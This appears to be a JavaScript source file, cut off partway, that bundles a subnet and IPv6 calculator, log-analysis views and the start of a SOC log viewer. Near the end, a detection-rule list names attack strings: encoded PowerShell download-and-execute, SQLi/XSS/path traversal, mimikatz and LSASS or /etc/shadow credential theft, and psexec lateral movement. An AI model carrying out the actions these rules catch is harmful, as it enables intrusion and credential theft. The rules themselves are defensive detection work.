/* =====================================================================
 * SOCIÉTÉ UNIVERSAL — PACOTE REDE, SOC, PKI, CONFIGDIFF & INCIDENTES
 * Integrações revisadas e otimizadas para a Gaveta de Apps:
 *  - SubnetPlannerApp (Dabblecraft2DevTeam/SubnetPlanner + m3hr4nn/ip-calculator)
 *  - LogLensApp (SysAdminDoc/LogLens - MIT)
 *  - SocLogViewerApp (Hariom5X/Soc-log-viewer - MIT)
 *  - ConfigDiffApp (eladser/SimpleConfigDiff - MIT)
 *  - PKIToolboxApp (YouKyi/pki-toolbox - MIT)
 *  - IncidentCanvasApp (kyan9400/incident-canvas - MIT)
 * ===================================================================== */
(function () {
    'use strict';

    const esc = (val) => (typeof window.escapeHtml === 'function'
        ? window.escapeHtml(String(val ?? ''))
        : String(val ?? '')
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#39;'));

    const toast = (msg, type = 'info') => {
        if (typeof window.showToast === 'function') window.showToast(msg, type);
    };
    const uid = (p = 'id') => `${p}_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 7)}`;
    const clamp = (v, n = 160) => (typeof v === 'string' ? v.trim().slice(0, n) : '');
    const syncBadges = () => {
        if (typeof window.ToolsAccordion !== 'undefined') window.ToolsAccordion.syncLivePills();
    };

    function dlFile(filename, content, mime = 'text/plain;charset=utf-8;') {
        const blob = new Blob([content], { type: mime });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = filename;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        URL.revokeObjectURL(url);
    }

    // =========================================================================
    // 1. SUBNETPLANNER + IP CALCULATOR (IPv4 RFC3021 / IPv6 BigInt / VLSM / IPAM)
    // =========================================================================
    const SubnetPlannerApp = {
        STORAGE_KEY: 'societe_ipam_v1',
        state: {
            tab: 'calc', // calc | vlsm | ipam | table
            ipam: [] // [{ id, site, vlan, prefix, status, desc }]
        },

        ip4ToInt(ip) {
            const parts = String(ip || '').trim().split('.');
            if (parts.length !== 4) return null;
            let n = 0;
            for (const p of parts) {
                if (!/^\d{1,3}$/.test(p)) return null;
                const v = Number(p);
                if (v < 0 || v > 255) return null;
                n = ((n << 8) | v) >>> 0;
            }
            return n;
        },

        intToIp4(n) {
            return [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join('.');
        },

        maskToPrefix4(maskStr) {
            const mInt = this.ip4ToInt(maskStr);
            if (mInt === null) return null;
            if (mInt === 0) return 0;
            // Verifica se bits 1 são contíguos da esquerda para direita
            const inv = (~mInt) >>> 0;
            if ((inv & (inv + 1)) !== 0) return null;
            return 32 - Math.log2(inv + 1);
        },

        calcIpv4(inputStr) {
            const raw = String(inputStr || '').trim();
            let ipPart = raw;
            let prefix = 24;
            if (raw.includes('/')) {
                const [a, b] = raw.split('/');
                ipPart = a.trim();
                const pStr = (b || '').trim();
                if (/^\d{1,2}$/.test(pStr)) {
                    prefix = Number(pStr);
                } else {
                    const pFromMask = this.maskToPrefix4(pStr);
                    if (pFromMask === null) return { error: 'Máscara ou prefixo IPv4 inválido.' };
                    prefix = pFromMask;
                }
            }
            if (prefix < 0 || prefix > 32) return { error: 'Prefixo IPv4 deve estar entre /0 e /32.' };
            const ipInt = this.ip4ToInt(ipPart);
            if (ipInt === null) return { error: 'Endereço IPv4 inválido (ex.: 192.168.10.5/24).' };

            const mask = prefix === 0 ? 0 : (0xffffffff << (32 - prefix)) >>> 0;
            const wildcard = (~mask) >>> 0;
            const network = (ipInt & mask) >>> 0;
            const broadcast = (network | wildcard) >>> 0;
            const total = 2 ** (32 - prefix);

            let usable = 0;
            let firstHost = '';
            let lastHost = '';
            let note = '';
            if (prefix === 32) {
                usable = 1;
                firstHost = this.intToIp4(network);
                lastHost = firstHost;
                note = 'Rota de host (/32 · RFC 3021)';
            } else if (prefix === 31) {
                usable = 2;
                firstHost = this.intToIp4(network);
                lastHost = this.intToIp4(broadcast);
                note = 'Enlace ponto-a-ponto (/31 · RFC 3021)';
            } else {
                usable = Math.max(0, total - 2);
                firstHost = this.intToIp4((network + 1) >>> 0);
                lastHost = this.intToIp4((broadcast - 1) >>> 0);
            }

            const firstOctet = (ipInt >>> 24) & 255;
            const cls = firstOctet < 128 ? 'A' : firstOctet < 192 ? 'B' : firstOctet < 224 ? 'C' : firstOctet < 240 ? 'D (Multicast)' : 'E (Reservado)';
            const isPrivate = firstOctet === 10 || (firstOctet === 172 && ((ipInt >>> 16) & 255) >= 16 && ((ipInt >>> 16) & 255) <= 31) || (firstOctet === 192 && ((ipInt >>> 16) & 255) === 168);

            return {
                version: 4,
                cidr: `${this.intToIp4(network)}/${prefix}`,
                ip: this.intToIp4(ipInt),
                prefix,
                network: this.intToIp4(network),
                broadcast: prefix >= 31 ? 'N/A (RFC 3021)' : this.intToIp4(broadcast),
                mask: this.intToIp4(mask),
                wildcard: this.intToIp4(wildcard),
                firstHost,
                lastHost,
                total,
                usable,
                scope: isPrivate ? 'Privado (RFC 1918)' : 'Público / Especial',
                ipClass: cls,
                note
            };
        },

        parseIpv6ToBigInt(addrStr) {
            let s = String(addrStr || '').trim().toLowerCase();
            if (!s) return null;
            const dbl = s.split('::');
            if (dbl.length > 2) return null;
            let groups = [];
            if (dbl.length === 2) {
                const left = dbl[0] ? dbl[0].split(':') : [];
                const right = dbl[1] ? dbl[1].split(':') : [];
                const missing = 8 - (left.length + right.length);
                if (missing < 1) return null;
                groups = [...left, ...Array(missing).fill('0'), ...right];
            } else {
                groups = s.split(':');
            }
            if (groups.length !== 8) return null;
            let res = 0n;
            for (const g of groups) {
                if (!/^[0-9a-f]{1,4}$/.test(g)) return null;
                res = (res << 16n) | BigInt(parseInt(g, 16));
            }
            return res;
        },

        bigIntToIpv6(val, compress = true) {
            const groups = [];
            for (let i = 7; i >= 0; i--) {
                groups.push(((val >> BigInt(i * 16)) & 0xffffn).toString(16));
            }
            if (!compress) return groups.map(g => g.padStart(4, '0')).join(':');
            // RFC 5952 longest zero run
            let bestStart = -1, bestLen = 0, curStart = -1, curLen = 0;
            groups.forEach((g, idx) => {
                if (g === '0') {
                    if (curStart === -1) { curStart = idx; curLen = 1; }
                    else curLen++;
                    if (curLen > bestLen) { bestStart = curStart; bestLen = curLen; }
                } else { curStart = -1; curLen = 0; }
            });
            if (bestLen < 2) return groups.join(':');
            const left = groups.slice(0, bestStart).join(':');
            const right = groups.slice(bestStart + bestLen).join(':');
            return `${left}::${right}`;
        },

        calcIpv6(inputStr) {
            const raw = String(inputStr || '').trim();
            const [addrPart, prefPart] = raw.split('/');
            const prefix = prefPart !== undefined ? Number(prefPart.trim()) : 64;
            if (!Number.isInteger(prefix) || prefix < 0 || prefix > 128) {
                return { error: 'Prefixo IPv6 deve estar entre /0 e /128.' };
            }
            const ipBig = this.parseIpv6ToBigInt(addrPart);
            if (ipBig === null) return { error: 'Endereço IPv6 inválido (ex.: 2001:db8:abcd::1/48).' };
            const hostBits = BigInt(128 - prefix);
            const allOnes = (1n << 128n) - 1n;
            const mask = prefix === 0 ? 0n : (allOnes ^ ((1n << hostBits) - 1n));
            const net = ipBig & mask;
            const last = net | ((1n << hostBits) - 1n);
            const total = 1n << hostBits;
            return {
                version: 6,
                cidr: `${this.bigIntToIpv6(net, true)}/${prefix}`,
                expanded: this.bigIntToIpv6(net, false),
                firstHost: this.bigIntToIpv6(net, true),
                lastHost: this.bigIntToIpv6(last, true),
                total: total > 10n ** 12n ? `2^${128 - prefix}` : total.toLocaleString('pt-BR'),
                prefix
            };
        },

        computeVlsm(baseCidr, reqText) {
            const base = this.calcIpv4(baseCidr);
            if (base.error) return { error: base.error };
            const baseStart = this.ip4ToInt(base.network);
            const baseEnd = (baseStart + base.total - 1) >>> 0;

            const reqs = String(reqText || '')
                .split(/\r?\n/)
                .map(l => l.trim())
                .filter(Boolean)
                .map((l, idx) => {
                    const [label, hostsStr] = l.includes(':') ? l.split(':') : [`Sub-rede ${idx + 1}`, l];
                    const hosts = Math.max(1, Number.parseInt((hostsStr || '').trim(), 10) || 1);
                    let need = hosts <= 2 && l.toLowerCase().includes('p2p') ? 2 : hosts + 2;
                    let p = 32;
                    while ((2 ** (32 - p)) < need && p > 0) p--;
                    if (hosts === 2 && l.toLowerCase().includes('p2p')) p = 31;
                    return { label: clamp(label, 40), reqHosts: hosts, prefix: p, size: 2 ** (32 - p) };
                })
                .sort((a, b) => b.size - a.size);

            let cursor = baseStart;
            const allocated = [];
            const overflow = [];

            for (const req of reqs) {
                const rem = cursor % req.size;
                if (rem !== 0) cursor = (cursor + (req.size - rem)) >>> 0;
                const end = cursor + req.size - 1;
                if (end > baseEnd) {
                    overflow.push(req);
                    continue;
                }
                const info = this.calcIpv4(`${this.intToIp4(cursor)}/${req.prefix}`);
                allocated.push({ ...req, ...info });
                cursor = (end + 1) >>> 0;
            }
            return { base, allocated, overflow, usedPct: Math.min(100, Math.round((allocated.reduce((s, a) => s + a.size, 0) / base.total) * 100)) };
        },

        loadIpam() {
            try {
                const raw = localStorage.getItem(this.STORAGE_KEY);
                if (raw) {
                    const arr = JSON.parse(raw);
                    if (Array.isArray(arr)) this.state.ipam = arr;
                }
            } catch (_) {}
        },

        saveIpam() {
            try { localStorage.setItem(this.STORAGE_KEY, JSON.stringify(this.state.ipam)); } catch (_) {}
            syncBadges();
        },

        renderCalcResult() {
            const box = document.getElementById('sub-calc-result');
            const inp = document.getElementById('sub-calc-input')?.value || '192.168.10.42/24';
            if (!box) return;
            const res = inp.includes(':') ? this.calcIpv6(inp) : this.calcIpv4(inp);
            if (res.error) {
                box.innerHTML = `<div class="p-3 rounded-2xl bg-rose-500/10 text-rose-600 text-xs font-semibold">${esc(res.error)}</div>`;
                return;
            }
            if (res.version === 6) {
                box.innerHTML = `
                    <div class="grid grid-cols-1 sm:grid-cols-2 gap-2.5 text-xs">
                        <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Prefixo Comprimido</span><span class="font-mono font-extrabold text-sm accent-text">${esc(res.cidr)}</span></div>
                        <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Total Endereços</span><span class="font-mono font-extrabold text-sm">${esc(res.total)}</span></div>
                        <div class="sm:col-span-2 p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Forma Expandida</span><span class="font-mono text-xs break-all">${esc(res.expanded)}</span></div>
                        <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Primeiro Endereço</span><span class="font-mono text-xs break-all">${esc(res.firstHost)}</span></div>
                        <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Último Endereço</span><span class="font-mono text-xs break-all">${esc(res.lastHost)}</span></div>
                    </div>
                `;
                return;
            }
            box.innerHTML = `
                ${res.note ? `<div class="p-2.5 rounded-xl bg-cyan-500/12 text-cyan-700 dark:text-cyan-300 text-xs font-bold mb-2">${esc(res.note)}</div>` : ''}
                <div class="grid grid-cols-2 sm:grid-cols-3 gap-2.5 text-xs">
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Rede Base (CIDR)</span><span class="font-mono font-extrabold accent-text">${esc(res.cidr)}</span></div>
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Broadcast</span><span class="font-mono font-bold">${esc(res.broadcast)}</span></div>
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Hosts Úteis</span><span class="font-mono font-extrabold text-emerald-600">${res.usable.toLocaleString('pt-BR')} <span class="text-slate-400 font-normal">(${res.total.toLocaleString('pt-BR')} IPs)</span></span></div>
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Máscara</span><span class="font-mono font-bold">${esc(res.mask)}</span></div>
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Wildcard</span><span class="font-mono font-bold">${esc(res.wildcard)}</span></div>
                    <div class="p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60"><span class="text-[10px] text-slate-400 uppercase font-bold block">Classe / Escopo</span><span class="font-bold">${esc(res.ipClass)} · ${esc(res.scope)}</span></div>
                    <div class="col-span-2 sm:col-span-3 p-3 rounded-2xl bg-slate-50 dark:bg-slate-800/60 flex flex-wrap justify-between gap-2">
                        <span><strong class="text-slate-400 uppercase text-[10px] mr-1">Faixa Útil:</strong><code class="font-mono font-bold">${esc(res.firstHost)} — ${esc(res.lastHost)}</code></span>
                    </div>
                </div>
            `;
        },

        renderCidrTable() {
            const tbody = document.getElementById('sub-cidr-tbody');
            if (!tbody) return;
            const rows = [];
            for (let p = 32; p >= 8; p--) {
                const mask = p === 0 ? 0 : (0xffffffff << (32 - p)) >>> 0;
                const total = 2 ** (32 - p);
                const usable = p === 32 ? 1 : p === 31 ? 2 : total - 2;
                rows.push(`
                    <tr class="border-b border-slate-100 dark:border-slate-800 text-xs hover:bg-slate-50 dark:hover:bg-slate-800/50 cursor-pointer" data-sub-pick-prefix="${p}">
                        <td class="py-1.5 px-2 font-mono font-extrabold accent-text">/${p}</td>
                        <td class="py-1.5 px-2 font-mono">${this.intToIp4(mask)}</td>
                        <td class="py-1.5 px-2 font-mono">${this.intToIp4((~mask) >>> 0)}</td>
                        <td class="py-1.5 px-2 font-mono text-right">${usable.toLocaleString('pt-BR')}</td>
                    </tr>
                `);
            }
            tbody.innerHTML = rows.join('');
        },

        renderIpam() {
            const tbody = document.getElementById('sub-ipam-tbody');
            if (!tbody) return;
            tbody.innerHTML = this.state.ipam.length ? this.state.ipam.map(item => `
                <tr class="border-b border-slate-100 dark:border-slate-800 text-xs">
                    <td class="py-2 pr-2 font-mono font-extrabold accent-text">${esc(item.prefix)}</td>
                    <td class="py-2 px-2 font-bold">${esc(item.site)}</td>
                    <td class="py-2 px-2 font-mono">${esc(item.vlan || '--')}</td>
                    <td class="py-2 px-2"><span class="px-2 py-0.5 rounded-full text-[10px] font-bold bg-emerald-500/15 text-emerald-600">${esc(item.status)}</span></td>
                    <td class="py-2 px-2 text-slate-400">${esc(item.desc || '--')}</td>
                    <td class="py-2 pl-2 text-right"><button type="button" data-sub-del-ipam="${esc(item.id)}" class="px-2 py-0.5 rounded-lg bg-rose-500/12 text-rose-600 text-[10px] font-bold">Excluir</button></td>
                </tr>
            `).join('') : '<tr><td colspan="6" class="py-6 text-center text-xs text-slate-400">Nenhum prefixo cadastrado no plano IPAM ainda.</td></tr>';
        },

        setTab(tab) {
            this.state.tab = tab;
            document.querySelectorAll('.sub-tab-btn').forEach(b => {
                const act = b.dataset.subTab === tab;
                b.className = `sub-tab-btn px-3 py-1.5 rounded-xl text-xs font-bold transition ${act ? 'accent-bg text-white' : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'}`;
            });
            document.querySelectorAll('.sub-pane').forEach(p => p.classList.toggle('hidden', p.dataset.subPane !== tab));
        },

        bindEvents() {
            this.loadIpam();
            document.querySelectorAll('.sub-tab-btn').forEach(b => b.addEventListener('click', () => this.setTab(b.dataset.subTab)));
            document.getElementById('sub-calc-form')?.addEventListener('submit', e => { e.preventDefault(); this.renderCalcResult(); });
            document.getElementById('sub-calc-input')?.addEventListener('input', () => this.renderCalcResult());
            document.querySelectorAll('[data-sub-preset]').forEach(b => b.addEventListener('click', () => {
                const inp = document.getElementById('sub-calc-input');
                if (inp) inp.value = b.dataset.subPreset;
                this.renderCalcResult();
            }));
            document.getElementById('sub-vlsm-btn')?.addEventListener('click', () => {
                const base = document.getElementById('sub-vlsm-base')?.value || '10.10.0.0/22';
                const reqs = document.getElementById('sub-vlsm-reqs')?.value || '';
                const res = this.computeVlsm(base, reqs);
                const box = document.getElementById('sub-vlsm-result');
                if (!box) return;
                if (res.error) { box.innerHTML = `<div class="p-3 rounded-xl bg-rose-500/10 text-rose-600 text-xs">${esc(res.error)}</div>`; return; }
                box.innerHTML = `
                    <div class="text-xs font-bold text-slate-500 mb-2">Uso do bloco ${esc(res.base.cidr)}: <span class="accent-text">${res.usedPct}% alocado</span> ${res.overflow.length ? `<span class="text-rose-600 ml-2">(${res.overflow.length} sem espaço)</span>` : ''}</div>
                    <div class="space-y-1.5">${res.allocated.map(a => `
                        <div class="p-2.5 rounded-xl bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-700 flex flex-wrap justify-between gap-2 text-xs">
                            <span><strong>${esc(a.label)}</strong> <span class="text-slate-400">(${a.reqHosts} req · ${a.usable} úteis)</span></span>
                            <code class="font-mono font-bold accent-text">${esc(a.cidr)} <span class="text-slate-400 font-normal">(${esc(a.firstHost)}–${esc(a.lastHost)})</span></code>
                        </div>
                    `).join('')}</div>
                `;
            });
            document.getElementById('sub-cidr-tbody')?.addEventListener('click', e => {
                const row = e.target.closest('[data-sub-pick-prefix]');
                if (!row) return;
                const inp = document.getElementById('sub-calc-input');
                const ip = (inp?.value || '192.168.1.0/24').split('/')[0];
                if (inp && !ip.includes(':')) {
                    inp.value = `${ip}/${row.dataset.subPickPrefix}`;
                    this.setTab('calc');
                    this.renderCalcResult();
                }
            });
            document.getElementById('sub-ipam-form')?.addEventListener('submit', e => {
                e.preventDefault();
                const prefixRaw = document.getElementById('sub-ipam-prefix')?.value || '';
                const parsed = prefixRaw.includes(':') ? this.calcIpv6(prefixRaw) : this.calcIpv4(prefixRaw);
                if (parsed.error) { toast(parsed.error, 'warning'); return; }
                this.state.ipam.push({
                    id: uid('ipam'),
                    prefix: parsed.cidr,
                    site: clamp(document.getElementById('sub-ipam-site')?.value || 'HQ', 40),
                    vlan: clamp(document.getElementById('sub-ipam-vlan')?.value || '', 16),
                    status: document.getElementById('sub-ipam-status')?.value || 'active',
                    desc: clamp(document.getElementById('sub-ipam-desc')?.value || '', 80)
                });
                e.target.reset();
                this.saveIpam();
                this.renderIpam();
                toast('Prefixo adicionado ao plano IPAM!', 'success');
            });
            document.getElementById('sub-ipam-tbody')?.addEventListener('click', e => {
                const del = e.target.closest('[data-sub-del-ipam]');
                if (del) {
                    this.state.ipam = this.state.ipam.filter(i => i.id !== del.dataset.subDelIpam);
                    this.saveIpam();
                    this.renderIpam();
                }
            });
            document.getElementById('sub-netbox-csv-btn')?.addEventListener('click', () => {
                const rows = ['prefix,site,vlan_id,status,description'];
                this.state.ipam.forEach(i => rows.push([i.prefix, `"${i.site}"`, i.vlan || '', i.status, `"${(i.desc || '').replace(/"/g, '""')}"`].join(',')));
                dlFile(`netbox_prefixes_${new Date().toISOString().slice(0, 10)}.csv`, rows.join('\n'), 'text/csv;charset=utf-8;');
                toast('CSV padrão NetBox exportado!', 'success');
            });

            this.renderCalcResult();
            this.renderCidrTable();
            this.renderIpam();
        }
    };

    // =========================================================================
    // SHARED LOG PARSER (usado por LogLensApp & SocLogViewerApp)
    // =========================================================================
    function parseRawLogs(rawText) {
        const lines = String(rawText || '').split(/\r?\n/).filter(l => l.trim()).slice(0, 20000);
        return lines.map((raw, idx) => {
            let level = 'INFO';
            let timestamp = '';
            let source = 'raw';
            let ip = '';
            let user = '';
            let host = '';
            let msg = raw;

            if (raw.trim().startsWith('{')) {
                try {
                    const obj = JSON.parse(raw);
                    source = 'json';
                    timestamp = String(obj.timestamp || obj.time || obj.ts || obj['@timestamp'] || '');
                    const lvl = String(obj.level || obj.severity || '').toUpperCase();
                    if (/ERR|CRIT|FATAL|ALERT|EMERG/.test(lvl)) level = 'ERROR';
                    else if (/WARN/.test(lvl)) level = 'WARN';
                    ip = String(obj.ip || obj.src_ip || obj.remote_addr || obj.clientIp || '');
                    user = String(obj.user || obj.username || obj.actor || '');
                    host = String(obj.host || obj.hostname || '');
                    msg = String(obj.message || obj.msg || obj.event || raw);
                } catch (_) {}
            }
            if (source === 'raw') {
                const tsMatch = raw.match(/(\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?Z?|[A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})/);
                if (tsMatch) timestamp = tsMatch[1];
                if (/\b(ERROR|CRIT|FATAL|ALERT|PANIC|500|502|503|401|403|FAIL(?:ED)?|DENIED)\b/i.test(raw)) level = 'ERROR';
                else if (/\b(WARN(?:ING)?|TIMEOUT|RETRY|SLOW|404)\b/i.test(raw)) level = 'WARN';
                const ipMatch = raw.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/);
                if (ipMatch) ip = ipMatch[0];
                const uMatch = raw.match(/\b(?:user|for|usr)[=: ]+([a-zA-Z0-9._-]{2,32})/i);
                if (uMatch) user = uMatch[1];
            }
            const template = msg
                .replace(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g, '<IP>')
                .replace(/\b[0-9a-f]{8}-[0-9a-f-]{27}\b/gi, '<UUID>')
                .replace(/\b\d+\b/g, '<N>');
            return { idx: idx + 1, raw, level, timestamp, source, ip, user, host, msg, template };
        });
    }

    // =========================================================================
    // 2. LOGLENSAPP (Observabilidade, Anomalias Z-Score & Clusters - MIT)
    // =========================================================================
    const LogLensApp = {
        state: {
            events: [],
            levelFilter: 'ALL',
            searchQuery: '',
            compareEvents: []
        },

        loadSample() {
            const sample = [
                '2026-12-08T10:00:01Z INFO nginx 10.0.0.15 GET /api/health 200 4ms',
                '2026-12-08T10:01:12Z INFO auth user=elison ip=177.22.10.5 login_ok',
                '2026-12-08T10:02:05Z WARN db-pool slow query 820ms table=sessions',
                '2026-12-08T10:03:01Z ERROR redis-01 connection refused 10.0.1.8:6379',
                '2026-12-08T10:03:02Z ERROR redis-01 connection refused 10.0.1.8:6379',
                '2026-12-08T10:03:04Z ERROR redis-01 connection refused 10.0.1.8:6379',
                '2026-12-08T10:03:05Z ERROR redis-01 connection refused 10.0.1.8:6379',
                '2026-12-08T10:03:07Z ERROR api-gw 502 upstream timeout request_id=991',
                '2026-12-08T10:04:10Z INFO nginx 10.0.0.15 GET /api/sync 200 18ms',
                '{"timestamp":"2026-12-08T10:05:00Z","level":"warn","message":"Disk usage at 87% on /var/log","host":"srv-app-02"}'
            ].join('\n');
            const ta = document.getElementById('ll-raw-input');
            if (ta) ta.value = sample;
            this.analyze(sample);
            toast('Logs de exemplo carregados no LogLens!', 'success');
        },

        analyze(rawText) {
            this.state.events = parseRawLogs(rawText);
            this.render();
        },

        render() {
            const evs = this.state.events;
            const errCount = evs.filter(e => e.level === 'ERROR').length;
            const warnCount = evs.filter(e => e.level === 'WARN').length;

            // Clustering de mensagens padronizadas
            const clustersMap = new Map();
            evs.forEach(e => {
                const cur = clustersMap.get(e.template) || { template: e.template, count: 0, level: e.level };
                cur.count++;
                clustersMap.set(e.template, cur);
            });
            const clusters = [...clustersMap.values()].sort((a, b) => b.count - a.count);

            // Timeline buckets + Z-score anomaly detection
            const buckets = 10;
            const bucketArr = Array.from({ length: buckets }, () => ({ total: 0, err: 0, warn: 0 }));
            evs.forEach((e, i) => {
                const b = Math.min(buckets - 1, Math.floor((i / Math.max(1, evs.length)) * buckets));
                bucketArr[b].total++;
                if (e.level === 'ERROR') bucketArr[b].err++;
                else if (e.level === 'WARN') bucketArr[b].warn++;
            });
            const errsPerBucket = bucketArr.map(b => b.err);
            const mean = errsPerBucket.reduce((s, v) => s + v, 0) / buckets;
            const std = Math.sqrt(errsPerBucket.reduce((s, v) => s + ((v - mean) ** 2), 0) / buckets) || 0.5;
            const anomalies = bucketArr.filter(b => b.err > 0 && ((b.err - mean) / std) >= 1.8).length;

            const setTxt = (id, v) => { const el = document.getElementById(id); if (el) el.textContent = String(v); };
            setTxt('ll-kpi-total', evs.length);
            setTxt('ll-kpi-errors', errCount);
            setTxt('ll-kpi-warns', warnCount);
            setTxt('ll-kpi-anomalies', anomalies);

            const tlBox = document.getElementById('ll-timeline-bars');
            if (tlBox) {
                const maxB = Math.max(1, ...bucketArr.map(b => b.total));
                tlBox.innerHTML = evs.length ? bucketArr.map((b, idx) => {
                    const z = (b.err - mean) / std;
                    const isAnom = b.err > 0 && z >= 1.8;
                    const h = Math.max(8, Math.round((b.total / maxB) * 100));
                    return `
                        <div class="flex-1 flex flex-col items-center gap-1" title="Janela ${idx + 1}: ${b.total} eventos (${b.err} erros, Z=${z.toFixed(1)})">
                            <div class="w-full h-16 bg-slate-100 dark:bg-slate-800 rounded-lg flex items-end p-0.5 relative">
                                <div class="w-full rounded ${isAnom ? 'bg-rose-600' : (b.err > 0 ? 'bg-amber-500' : 'bg-sky-500')}" style="height:${h}%"></div>
                                ${isAnom ? '<span class="absolute -top-1.5 right-0 w-2 h-2 rounded-full bg-rose-600"></span>' : ''}
                            </div>
                            <span class="text-[9px] font-mono text-slate-400">W${idx + 1}</span>
                        </div>
                    `;
                }).join('') : '<div class="text-xs text-slate-400 py-3 w-full text-center">Carregue ou cole logs para gerar a linha do tempo.</div>';
            }

            const clBox = document.getElementById('ll-clusters-list');
            if (clBox) {
                clBox.innerHTML = clusters.slice(0, 8).map(c => `
                    <div class="flex items-center justify-between gap-2 px-3 py-1.5 rounded-xl bg-white dark:bg-slate-900 border border-slate-200/70 dark:border-slate-700 text-xs">
                        <span class="font-mono text-[11px] truncate">${esc(c.template)}</span>
                        <span class="px-2 py-0.5 rounded-full text-[10px] font-bold bg-slate-100 dark:bg-slate-800 shrink-0">${c.count}x</span>
                    </div>
                `).join('') || '<div class="text-xs text-slate-400">Sem padrões agrupados.</div>';
            }

            const q = (this.state.searchQuery || '').trim().toLowerCase();
            let list = evs;
            if (this.state.levelFilter !== 'ALL') list = list.filter(e => e.level === this.state.levelFilter);
            if (q) list = list.filter(e => e.raw.toLowerCase().includes(q));

            const rowsBox = document.getElementById('ll-events-list');
            if (rowsBox) {
                rowsBox.innerHTML = list.slice(0, 250).map(e => {
                    const lvlCls = e.level === 'ERROR' ? 'bg-rose-500/15 text-rose-600' : e.level === 'WARN' ? 'bg-amber-500/15 text-amber-700 dark:text-amber-300' : 'bg-emerald-500/15 text-emerald-600';
                    return `
                        <div class="px-3 py-1.5 rounded-xl bg-white dark:bg-slate-900 border border-slate-200/60 dark:border-slate-800 flex items-start gap-2 text-[11px] font-mono">
                            <span class="text-slate-400 shrink-0">#${e.idx}</span>
                            <span class="px-1.5 py-0.2 rounded font-bold shrink-0 ${lvlCls}">${e.level}</span>
                            <span class="break-all text-slate-700 dark:text-slate-200">${esc(e.raw)}</span>
                        </div>
                    `;
                }).join('') || '<div class="text-xs text-slate-400 py-4 text-center">Nenhum evento para exibir.</div>';
            }
        },

        bindEvents() {
            document.getElementById('ll-sample-btn')?.addEventListener('click', () => this.loadSample());
            document.getElementById('ll-analyze-btn')?.addEventListener('click', () => {
                this.analyze(document.getElementById('ll-raw-input')?.value || '');
            });
            document.getElementById('ll-file-input')?.addEventListener('change', async e => {
                const files = [...(e.target.files || [])];
                if (!files.length) return;
                const texts = await Promise.all(files.map(f => f.text()));
                const joined = texts.join('\n');
                const ta = document.getElementById('ll-raw-input');
                if (ta) ta.value = joined.slice(0, 120000);
                this.analyze(joined);
                toast(`${files.length} arquivo(s) analisado(s) localmente.`, 'success');
            });
            document.getElementById('ll-search-input')?.addEventListener('input', e => {
                this.state.searchQuery = e.target.value || '';
                this.render();
            });
            document.querySelectorAll('.ll-lvl-btn').forEach(b => b.addEventListener('click', () => {
                this.state.levelFilter = b.dataset.llLvl;
                document.querySelectorAll('.ll-lvl-btn').forEach(x => {
                    const act = x === b;
                    x.className = `ll-lvl-btn px-2.5 py-1 rounded-xl text-[11px] font-bold ${act ? 'accent-bg text-white' : 'bg-slate-100 dark:bg-slate-800 text-slate-600 dark:text-slate-300'}`;
                });
                this.render();
            }));
            this.render();
        }
    };

    // =========================================================================
    // 3. SOCLOGVIEWERAPP (Detecções MITRE ATT&CK, UEBA, IOCs & Redação - MIT)
    // =========================================================================
    const SocLogViewerApp = {
        RULES: [
            { id: 'T1059.001', tactic: 'Execution', sev: 'CRITICAL', title: 'PowerShell Codificado / Ofuscado', re: /powershell.*(-enc|-encodedcommand|-w\s+hidden|iex\s*\(|downloadstring)/i },
            { id: 'T1110', tactic: 'Credential Access', sev: 'HIGH', title: 'Possível Força Bruta de Autenticação', re: /(failed password|invalid user|authentication failure|401 unauthorized|logon failure)/i },
            { id: 'T1190', tactic: 'Initial Access', sev: 'CRITICAL', title: 'Tentativa SQLi / XSS / Path Traversal', re: /(\bunion\s+select\b|<script>|etc\/passwd|\.\.\/\.\.\/|xp_cmdshell|or\s+1=1)/i },
            { id: 'T1003', tactic: 'Credential Access', sev: 'CRITICAL', title: 'Acesso Suspeito a Credenciais / LSASS', re: /(lsass|mimikatz|sekurlsa|ntds\.dit|sam\s+dump|\/etc\/shadow)/i },
            { id: 'T1021', tactic: 'Lateral Movement', sev: 'MEDIUM', title: 'Movimentação Lateral (SMB/WinRM/SSH/RDP)', re: /(psexec|wmic\s+\/node|winrm|mstsc|ssh\s+.*root@|port\s+445|3389)/i },
